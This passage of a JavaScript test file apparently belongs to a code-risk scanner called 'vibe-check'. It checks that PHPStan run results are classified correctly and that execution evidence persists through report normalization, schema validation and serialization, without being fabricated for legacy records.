test('MT8: a passed run with a non-zero error anchor is never accepted as complete', () => {
  const parsed = parsePhpstanRun(JSON.stringify({ tool: 'phpstan', result: 'passed', errors: 5 }), '/repo');
  assert.equal(parsed.ok, true);
  assert.notEqual(parsed.completeness, 'complete');
  assert.equal(parsed.completeness, 'partial');
});

// ---------------------------------------------------------------------------
// Option B — persistence chain and historical compatibility
// ---------------------------------------------------------------------------

test('Option B: execution evidence survives normalization, report construction, schema validation, serialization and reading', async () => {
  const evidence = VALID_EVIDENCE();
  const declared = executionRecord('phpstan', 'completed-with-findings', {
    matches: 1,
    completeness: 'complete',
    semanticContext: 'unknown',
    effectiveIdentity: deriveEffectiveIdentity(evidence),
    executionEvidence: evidence,
  });
  assert.ok(declared.executionEvidence, 'evidence present on the declared record');
  const normalized = normalizeExecution(declared);
  assert.ok(normalized.executionEvidence, 'evidence survives normalizeExecution');

  // Report construction: a minimal schema-conformant v2 report carrying the record.
  const report = /** @type {import('../src/types.mjs').Report} */ (/** @type {unknown} */ ({
    schemaVersion: 2,
    engine: { name: 'vibe-check', version: '0.1.0', commit: 'test' },
    generatedAt: '2026-12-14T10:00:00Z',
    riskScore: { total: 0, max: 350, tier: 'green', riskPercentage: 0 },
    pillars: [],
    findings: [],
    dependencies: { total: 0, critical: 0, high: 0, medium: 0, low: 0 },
    skippedProviders: [],
    providerExecution: [normalized],
  }));
  const errors = validate(createValidator(), await loadSchema(REPORT_SCHEMA_V2_PATH), report);
  assert.equal(errors.length, 0, `report must validate against the amended schema: ${errors.map((e) => JSON.stringify(e)).join('; ')}`);

  const serialized = JSON.parse(JSON.stringify(report));
  const read = normalizeForConsumers(serialized, 2);
  const execution = read.providerExecution?.[0];
  assert.ok(execution?.executionEvidence, 'evidence survives serialization and reading');
  const roundTripped = /** @type {ExecutionEvidence} */ (/** @type {unknown} */ (execution?.executionEvidence));
  assert.equal(roundTripped.attempts.length, 1);
  assert.deepEqual(roundTripped.populationSelection, { attempt: 1, reason: 'initial-retained' });
  assert.deepEqual(roundTripped.launcherVersionProbe, { version: '2.3.1', status: 'ok' });
  // MT6 extension: the per-attempt accounting must survive the full chain.
  assert.equal(roundTripped.attempts[0].reportedDiagnostics, 1);
  assert.equal(roundTripped.attempts[0].rawDiagnostics, 1);
  assert.equal(roundTripped.attempts[0].retainedDiagnostics, 1);
  assert.equal(roundTripped.attempts[0].excludedDiagnostics, 0);
  assert.equal(roundTripped.attempts[0].malformedDiagnostics, 0);
  assert.equal(roundTripped.attempts[0].toolErrors, 0);
  assert.equal(roundTripped.attempts[0].populationEnumerated, true);
});

test('Option B: historical reports without evidence read cleanly — nothing fabricated', async () => {
  const legacy = executionRecord('phpstan', 'completed-with-findings', { matches: 1 });
  assert.equal(legacy.executionEvidence, undefined, 'the property must be ABSENT, not defaulted');
  const normalized = normalizeExecution(legacy);
  assert.equal(normalized.executionEvidence, undefined, 'normalizeExecution must not fabricate evidence');
  const report = /** @type {import('../src/types.mjs').Report} */ (/** @type {unknown} */ ({
    schemaVersion: 2,
    engine: { name: 'vibe-check', version: '0.1.0', commit: 'test' },
    generatedAt: '2026-12-14T10:00:00Z',
    riskScore: { total: 0, max: 350, tier: 'green', riskPercentage: 0 },
    pillars: [],
    findings: [],
    dependencies: { total: 0, critical: 0, high: 0, medium: 0, low: 0 },
    skippedProviders: [],
    providerExecution: [normalized],
  }));
  const errors = validate(createValidator(), await loadSchema(REPORT_SCHEMA_V2_PATH), report);
  assert.equal(errors.length, 0, 'historical-shaped records must remain valid against the amended schema');
  const read = normalizeForConsumers(JSON.parse(JSON.stringify(report)), 2);
  assert.equal(read.providerExecution?.[0]?.executionEvidence, undefined, 'the reader never fabricates evidence');
});
